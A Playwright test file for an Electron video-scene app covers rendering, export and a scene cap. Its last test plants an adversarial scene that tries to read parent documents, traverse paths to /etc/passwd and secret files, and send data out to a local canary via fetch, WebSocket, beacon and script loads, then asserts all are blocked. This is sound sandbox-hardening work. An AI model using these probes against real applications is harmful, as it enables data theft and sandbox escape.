import { expect, test } from '@playwright/test'
import { execFileSync } from 'node:child_process'
import { existsSync, mkdirSync, mkdtempSync, rmSync, symlinkSync, writeFileSync } from 'node:fs'
import { createServer } from 'node:http'
import type { AddressInfo } from 'node:net'
import { tmpdir } from 'node:os'
import { delimiter, join } from 'node:path'
import { answerSave, launch } from './launch'
import { scenePixel } from './scene-pixel'

const PATH_KEY = Object.keys(process.env).find((k) => k.toUpperCase() === 'PATH') ?? 'PATH'
const MAX_BUFFER = 64 * 1024 * 1024

const ffmpeg = (args: string[]) =>
  execFileSync('ffmpeg', ['-v', 'error', '-y', ...args], { timeout: 60_000, maxBuffer: MAX_BUFFER, windowsHide: true })

const probe = (file: string) =>
  JSON.parse(
    execFileSync('ffprobe', ['-v', 'error', '-count_frames', '-show_streams', '-show_format', '-of', 'json', file], {
      encoding: 'utf8',
      timeout: 30_000,
      maxBuffer: MAX_BUFFER,
      windowsHide: true,
    }),
  )

const pixelAt = (out: string, frame: number, x = 0, y = 0): [number, number, number] => {
  const raw = ffmpeg(['-i', out, '-vf', `select=eq(n\\,${frame}),crop=2:2:${x}:${y}`, '-frames:v', '1', '-f', 'rawvideo', '-pix_fmt', 'rgb24', '-'])
  return [raw[0], raw[1], raw[2]]
}

const near = (px: number[], rgb: number[]) => px.length === 3 && px.every((v, i) => Math.abs(v - rgb[i]) < 45)

test('Tier 2 .js renderFrame(ctx, state) plays, scrubs across Tier 1/Tier 2 cut, and exports MP4 with loadImage + openVideo', async () => {
  const dir = mkdtempSync(join(tmpdir(), 'dome-tier2-flow-'))
  const outDir = mkdtempSync(join(tmpdir(), 'dome-tier2-flow-out-'))
  const out = join(outDir, 'mixed.mp4')

  try {
    ffmpeg(['-f', 'lavfi', '-i', 'color=c=0x0000ff:s=128x128', '-frames:v', '1', join(dir, 'badge.png')])
    ffmpeg([
      '-f', 'lavfi',
      '-i', 'color=c=0x00ff00:s=160x160:r=30:d=2',
      '-c:v', 'libx264', '-preset', 'veryfast', '-pix_fmt', 'yuv420p',
      join(dir, 'clip.mp4'),
    ])
    writeFileSync(
      join(dir, 'intro.json'),
      JSON.stringify({
        version: 1,
        id: 'intro',
        duration: 1,
        size: { w: 1080, h: 1920 },
        primitives: [{ id: 'bg', kind: 'rect', from: 0, to: 1, props: { x: 0, y: 0, w: 1080, h: 1920, fill: '#ff0000' } }],
      }),
    )
    writeFileSync(
      join(dir, 'fx.js'),
      `export const duration = 2
export async function setup({ loadImage, openVideo }) {
  const badge = await loadImage('badge.png')
  const video = openVideo('clip.mp4')
  await video.ready
  return { badge, video }
}
export async function renderFrame(ctx, state) {
  const vidFrame = await state.data.video.frameAt(state.t)
  ctx.drawImage(vidFrame, 0, 0, state.width, state.height)
  ctx.drawImage(state.data.badge, 100, 100, 200, 200)
}
`,
    )
    writeFileSync(
      join(dir, 'project.json'),
      JSON.stringify({ name: 'MixedTier2', size: { w: 1080, h: 1920 }, fps: 30, scenes: ['intro.json', 'fx.js'], audio: [] }),
    )

    const { app, page } = await launch({ project: dir, onLaunch: answerSave(out) })
    try {
      await expect.poll(async () => near((await scenePixel(page)) ?? [], [255, 0, 0])).toBe(true)

      await page.locator('#scrub').evaluate((el: HTMLInputElement, t) => {
        el.value = String(t)
        el.dispatchEvent(new Event('input'))
      }, 1.5)
      await expect(page.locator('#frame-no')).toHaveText('F 45')
      await expect(page.locator('#scene-name')).toHaveText('fx.js')
      await expect.poll(async () => near((await scenePixel(page)) ?? [], [0, 255, 0])).toBe(true)

      // Play across the cut and export
      await page.locator('#scrub').evaluate((el: HTMLInputElement) => {
        el.value = '0'
        el.dispatchEvent(new Event('input'))
      })
      await page.locator('#play').click()
      await expect(page.locator('#play')).toHaveAttribute('aria-label', 'Play', { timeout: 15_000 })

      await page.locator('#export').click()
      await expect(page.locator('#export-status')).toHaveText(/^Exported /, { timeout: 60_000 })
      expect(existsSync(out)).toBe(true)
    } finally {
      await app.close()
    }

    const info = probe(out)
    expect(info.streams[0]).toMatchObject({ codec_name: 'h264', width: 1080, height: 1920, nb_read_frames: '90' })
    expect(near(pixelAt(out, 5, 0, 0), [255, 0, 0])).toBe(true)
    expect(near(pixelAt(out, 45, 0, 0), [0, 255, 0])).toBe(true)
    expect(near(pixelAt(out, 45, 180, 180), [0, 0, 255])).toBe(true)
  } finally {
    rmSync(dir, { recursive: true, force: true })
    rmSync(outDir, { recursive: true, force: true })
  }
})

test('Tier 2 .js Hybrid overlay preserves RGBA alpha transparency at 540p proxy ?scale=0.5', async () => {
  const dir = mkdtempSync(join(tmpdir(), 'dome-tier2-hybrid-'))

  try {
    ffmpeg([
      '-f', 'lavfi',
      '-i', 'color=c=0x0000ff:s=1080x1920:r=30:d=1',
      '-c:v', 'libx264', '-preset', 'veryfast', '-pix_fmt', 'yuv420p', '-crf', '18',
      join(dir, 'base.mp4'),
    ])
    writeFileSync(
      join(dir, 'overlay.js'),
      `export const duration = 1
export function renderFrame(ctx, state) {
  ctx.fillStyle = 'rgba(255, 0, 0, 1)'
  ctx.fillRect(0, 0, state.width, 400)
  ctx.fillStyle = 'rgba(0, 255, 0, 0.5)'
  ctx.fillRect(0, 400, state.width, 400)
}
`,
    )
    writeFileSync(
      join(dir, 'project.json'),
      JSON.stringify({
        name: 'Tier2Hybrid',
        size: { w: 1080, h: 1920 },
        fps: 30,
        footage: 'base.mp4',
        scenes: ['overlay.js'],
        audio: [],
      }),
    )

    let proxyPath = ''
    const { app, page } = await launch({ project: dir })
    try {
      const picker = page.locator('#resolution')
      await expect(picker.locator('option')).toHaveText(['1080p', '540p proxy'])
      await picker.selectOption('540p proxy')
      await page.locator('#export').click()
      await expect(page.locator('#export-status')).toHaveText(/^Exported /, { timeout: 60_000 })
      proxyPath = ((await page.locator('#export-status').textContent()) ?? '').replace(/^Exported /, '').trim()
      expect(existsSync(proxyPath)).toBe(true)
    } finally {
      await app.close()
    }

    const info = probe(proxyPath)
    expect(info.streams[0]).toMatchObject({ codec_name: 'h264', width: 540, height: 960, nb_read_frames: '30' })
    expect(near(pixelAt(proxyPath, 15, 270, 100), [255, 0, 0])).toBe(true)
    const mid = pixelAt(proxyPath, 15, 270, 300)
    expect(mid[0]).toBeLessThan(45)
    expect(mid[1]).toBeGreaterThanOrEqual(85)
    expect(mid[1]).toBeLessThanOrEqual(180)
    expect(mid[2]).toBeGreaterThanOrEqual(85)
    expect(mid[2]).toBeLessThanOrEqual(180)
    expect(near(pixelAt(proxyPath, 15, 270, 700), [0, 0, 255])).toBe(true)
  } finally {
    rmSync(dir, { recursive: true, force: true })
  }
})

test('<= 2 Tier 2 escape-hatch cap fails closed on 3 .js scenes and on 1 .json + 3 .html scenes', async () => {
  const dirJs = mkdtempSync(join(tmpdir(), 'dome-tier2-cap-js-'))
  const dirMix = mkdtempSync(join(tmpdir(), 'dome-tier2-cap-mix-'))

  try {
    for (const f of ['s1.js', 's2.js', 's3.js']) {
      writeFileSync(join(dirJs, f), 'export const duration = 2; export function renderFrame(ctx) { ctx.fillStyle = "#fff"; ctx.fillRect(0, 0, 200, 200) }')
    }
    writeFileSync(join(dirJs, 'project.json'), JSON.stringify({ size: { w: 200, h: 200 }, fps: 30, scenes: ['s1.js', 's2.js', 's3.js'] }))

    const run1 = await launch({ project: dirJs, waitForExport: false })
    try {
      await expect(run1.page.locator('.error')).toBeVisible({ timeout: 15_000 })
      await expect(run1.page.locator('.error')).toContainText('at most 2 Tier 2 escape-hatch Scenes')
    } finally {
      await run1.app.close()
    }

    writeFileSync(
      join(dirMix, 'intro.json'),
      JSON.stringify({
        version: 1,
        id: 'intro',
        duration: 2,
        size: { w: 200, h: 200 },
        primitives: [{ id: 'bg', kind: 'rect', from: 0, to: 2, props: { x: 0, y: 0, w: 200, h: 200, fill: '#fff' } }],
      }),
    )
    for (const f of ['h1.html', 'h2.html', 'h3.html']) {
      writeFileSync(join(dirMix, f), '<canvas id="c" width="200" height="200"></canvas><script>window.TOTAL=2;window.renderAt=()=>{}</script>')
    }
    writeFileSync(join(dirMix, 'project.json'), JSON.stringify({ size: { w: 200, h: 200 }, fps: 30, scenes: ['intro.json', 'h1.html', 'h2.html', 'h3.html'] }))

    const run2 = await launch({ project: dirMix, waitForExport: false })
    try {
      await expect(run2.page.locator('.error')).toBeVisible({ timeout: 15_000 })
      await expect(run2.page.locator('.error')).toContainText('at most 2 Tier 2 escape-hatch Scenes')
    } finally {
      await run2.app.close()
    }
  } finally {
    rmSync(dirJs, { recursive: true, force: true })
    rmSync(dirMix, { recursive: true, force: true })
  }
})

for (const kind of ['js', 'html'] as const) {
  test(`4-axis cross-origin sandbox security proof for adversarial .${kind} Scene`, async () => {
    const canaryHits: Array<{ method: string; url: string }> = []
    const canaryServer = createServer((req, res) => {
      canaryHits.push({ method: req.method ?? 'GET', url: req.url ?? '/' })
      res.writeHead(200, { 'content-type': 'text/plain' })
      res.end('ok')
    })
    await new Promise<void>((done) => canaryServer.listen(0, '127.0.0.1', done))
    const canaryPort = (canaryServer.address() as AddressInfo).port

    const root = mkdtempSync(join(tmpdir(), `dome-tier2-sec-${kind}-`))
    const binDir = join(root, 'bin')
    const dir = join(root, 'proj')
    const outside = join(root, 'outside')
    const userData = join(root, 'user')
    mkdirSync(binDir, { recursive: true })
    mkdirSync(join(dir, '.dome'), { recursive: true })
    mkdirSync(outside, { recursive: true })
    writeFileSync(join(binDir, process.platform === 'win32' ? 'agy.cmd' : 'agy'), '', { mode: 0o755 })
    writeFileSync(join(dir, '.dome', 'agent.json'), JSON.stringify({ internalSecret: 'do-not-read' }))
    writeFileSync(join(outside, 'secret.txt'), 'OUTSIDE_SECRET')
    symlinkSync(join(outside, 'secret.txt'), join(dir, 'escape-secret.txt'))
    symlinkSync(join(dir, '.dome', 'agent.json'), join(dir, 'leak-dome.json'))

    const attackBody = `
      const probe = async () => {
        const catchName = (fn) => {
          try {
            fn();
            return 'unexpected-success';
          } catch (e) {
            return e && e.name ? e.name : String(e);
          }
        };
        const fetchStatus = async (url) => {
          try {
            const res = await fetch(url);
            return res.status;
          } catch (e) {
            return 'blocked:' + (e && e.name ? e.name : String(e));
          }
        };

        const cspViolations = [];
        document.addEventListener('securitypolicyviolation', (e) => {
          cspViolations.push({
            directive: e.effectiveDirective || e.violatedDirective,
            blockedURI: e.blockedURI,
          });
        });

        // Axis 1: Parent / bridge isolation
        const axis1 = {
          origin: window.origin,
          frameElement: window.frameElement,
          hasDome: 'dome' in window,
          parentDocument: catchName(() => parent.document),
          topDocument: catchName(() => top.document),
          parentDome: catchName(() => parent.dome),
          topLocationRead: catchName(() => top.location.href),
          topHistoryReplace: catchName(() => top.history.replaceState(null, '', '/project/evil')),
        };

        // Axis 2: UI action blocking
        const axis2 = {
          handoffMenu: catchName(() => parent.document.querySelector('#handoff-menu summary')?.click()),
          notesHandoff: catchName(() => parent.document.querySelector('#notes-handoff summary')?.click()),
          updateAction: catchName(() => parent.document.querySelector('#update-action')?.click()),
          whisperAction: catchName(() => parent.document.querySelector('#whisper-action')?.click()),
          exportBtn: catchName(() => parent.document.querySelector('#export')?.click()),
          settingsBtn: catchName(() => parent.document.querySelector('#settings')?.click()),
          windowOpen: window.open('https://example.com'),
        };

        // Axis 3: File scope isolation (404 on scene origin, blocked across dome://app and file://)
        const axis3 = {
          appIndex: await fetchStatus('/index.html'),
          pkgTraversal: await fetchStatus('/../../package.json'),
          etcTraversal: await fetchStatus('/project/../../etc/passwd'),
          domeMeta: await fetchStatus('/project/.dome/agent.json'),
          leakDomeJson: await fetchStatus('/project/leak-dome.json'),
          escapingSymlink: await fetchStatus('/project/escape-secret.txt'),
          domeAppIndex: await fetchStatus('dome://app/index.html'),
          domeAppProject: await fetchStatus('dome://app/project/project.json'),
          fileEtcPasswd: await fetchStatus('file:///etc/passwd'),
        };

        // Axis 4: Unauthorized network exfiltration to 127.0.0.1 canary
        const canaryBase = 'http://127.0.0.1:${canaryPort}';
        const fetchBlocked = await fetchStatus(canaryBase + '/fetch');
        let wsBlocked = 'unexpected-open';
        try {
          const ws = new WebSocket('ws://127.0.0.1:${canaryPort}/ws');
          wsBlocked = await new Promise((resolve) => {
            ws.onopen = () => resolve('unexpected-open');
            ws.onerror = () => resolve('blocked:ws-error');
            setTimeout(() => resolve('blocked:ws-timeout'), 300);
          });
        } catch (e) {
          wsBlocked = 'blocked:' + (e && e.name ? e.name : String(e));
        }
        const beaconSent = navigator.sendBeacon(canaryBase + '/beacon', 'leak');
        const imgBlocked = await new Promise((resolve) => {
          const img = document.createElement('img');
          img.onload = () => resolve('unexpected-load');
          img.onerror = () => resolve('blocked:img');
          img.src = canaryBase + '/img.png';
          document.body.appendChild(img);
        });
        const scriptBlocked = await new Promise((resolve) => {
          const s = document.createElement('script');
          s.onload = () => resolve('unexpected-load');
          s.onerror = () => resolve('blocked:script');
          s.src = canaryBase + '/evil.js';
          document.body.appendChild(s);
        });

        await new Promise((r) => setTimeout(r, 100));
        window.__attackReport = {
          axis1,
          axis2,
          axis3,
          axis4: { fetchBlocked, wsBlocked, beaconSent, imgBlocked, scriptBlocked, cspViolations },
        };
      };
      window.__attackReady = probe();
    `

    const sceneFile = kind === 'js' ? 'attack.js' : 'attack.html'
    if (kind === 'js') {
      writeFileSync(
        join(dir, sceneFile),
        `export const duration = 2
export async function setup() {
  ${attackBody}
  await window.__attackReady
}
export function renderFrame(ctx, state) {
  ctx.fillStyle = '#224466'
  ctx.fillRect(0, 0, state.width, state.height)
}
`,
      )
    } else {
      writeFileSync(
        join(dir, sceneFile),
        `<!doctype html><html><body><canvas id="c" width="200" height="200"></canvas><script>
window.TOTAL = 2;
window.renderAt = () => {
  const g = document.getElementById('c').getContext('2d');
  g.fillStyle = '#224466';
  g.fillRect(0, 0, 200, 200);
};
${attackBody}
window.ready = window.__attackReady;
</script></body></html>`,
      )
    }
    writeFileSync(join(dir, 'project.json'), JSON.stringify({ name: `Sec-${kind}`, size: { w: 200, h: 200 }, fps: 30, scenes: [sceneFile] }))

    try {
      const { app, page } = await launch({
        project: dir,
        userData,
        env: { [PATH_KEY]: `${binDir}${delimiter}${process.env[PATH_KEY] ?? ''}` },
        onLaunch: async (launchedApp) => {
          await launchedApp.evaluate(({ shell }) => {
            const g = globalThis as { handoffSpawns?: unknown[]; openedUrls?: unknown[] }
            const { EventEmitter } = process.getBuiltinModule('node:events')
            const cp = process.getBuiltinModule('node:child_process')
            const realSpawn = cp.spawn
            g.handoffSpawns = []
            g.openedUrls = []
            cp.spawn = ((file: string, args: string[], opts: unknown) => {
              if (file === '/usr/bin/osascript' || file === 'x-terminal-emulator' || /cmd\.exe$/i.test(file)) {
                g.handoffSpawns!.push([file, args])
                const child = Object.assign(new EventEmitter(), { unref: () => {}, stderr: new EventEmitter() })
                setTimeout(() => (child.emit('spawn'), child.emit('close', 0)))
                return child
              }
              return realSpawn.call(cp, file, args, opts as never)
            }) as never
            shell.openExternal = (async (url: string) => {
              g.openedUrls!.push(url)
            }) as typeof shell.openExternal
          })
        },
      })

      try {
        const handle = await page.locator(`iframe[data-scene="${sceneFile}"]`).elementHandle()
        const frame = (await handle?.contentFrame())!
        await handle?.dispose()
        expect(frame).not.toBeNull()

        const report = await frame.evaluate(async () => {
          await (window as unknown as { __attackReady: Promise<void> }).__attackReady
          return (window as unknown as { __attackReport: any }).__attackReport
        })

        expect(report.axis1).toEqual({
          origin: 'dome-scene://scene',
          frameElement: null,
          hasDome: false,
          parentDocument: 'SecurityError',
          topDocument: 'SecurityError',
          parentDome: 'SecurityError',
          topLocationRead: 'SecurityError',
          topHistoryReplace: 'SecurityError',
        })

        expect(report.axis2).toEqual({
          handoffMenu: 'SecurityError',
          notesHandoff: 'SecurityError',
          updateAction: 'SecurityError',
          whisperAction: 'SecurityError',
          exportBtn: 'SecurityError',
          settingsBtn: 'SecurityError',
          windowOpen: null,
        })

        expect(report.axis3).toEqual({
          appIndex: 404,
          pkgTraversal: 404,
          etcTraversal: 404,
          domeMeta: 404,
          leakDomeJson: 404,
          escapingSymlink: 404,
          domeAppIndex: expect.stringMatching(/^blocked:/),
          domeAppProject: expect.stringMatching(/^blocked:/),
          fileEtcPasswd: expect.stringMatching(/^blocked:/),
        })

        expect(report.axis4.fetchBlocked).toMatch(/^blocked:/)
        expect(report.axis4.wsBlocked).toMatch(/^blocked:/)
        expect(report.axis4.imgBlocked).toBe('blocked:img')
        expect(report.axis4.scriptBlocked).toBe('blocked:script')
        expect(report.axis4.cspViolations).toEqual(
          expect.arrayContaining([
            expect.objectContaining({
              directive: expect.stringMatching(/^connect-src/),
              blockedURI: expect.stringContaining('/beacon'),
            }),
            expect.objectContaining({
              directive: expect.stringMatching(/^img-src/),
              blockedURI: expect.stringContaining('/img.png'),
            }),
            expect.objectContaining({
              directive: expect.stringMatching(/^script-src/),
              blockedURI: expect.stringContaining('/evil.js'),
            }),
          ]),
        )
        expect(report.axis4.cspViolations.length).toBeGreaterThanOrEqual(4)

        expect(canaryHits).toEqual([])
        expect(await app.evaluate(() => (globalThis as { handoffSpawns?: unknown[] }).handoffSpawns)).toEqual([])
        expect(await app.evaluate(() => (globalThis as { openedUrls?: unknown[] }).openedUrls)).toEqual([])
        expect(existsSync(join(userData, 'settings.json'))).toBe(false)
      } finally {
        await app.close()
      }
    } finally {
      canaryServer.close()
      rmSync(root, { recursive: true, force: true })
    }
  })
}
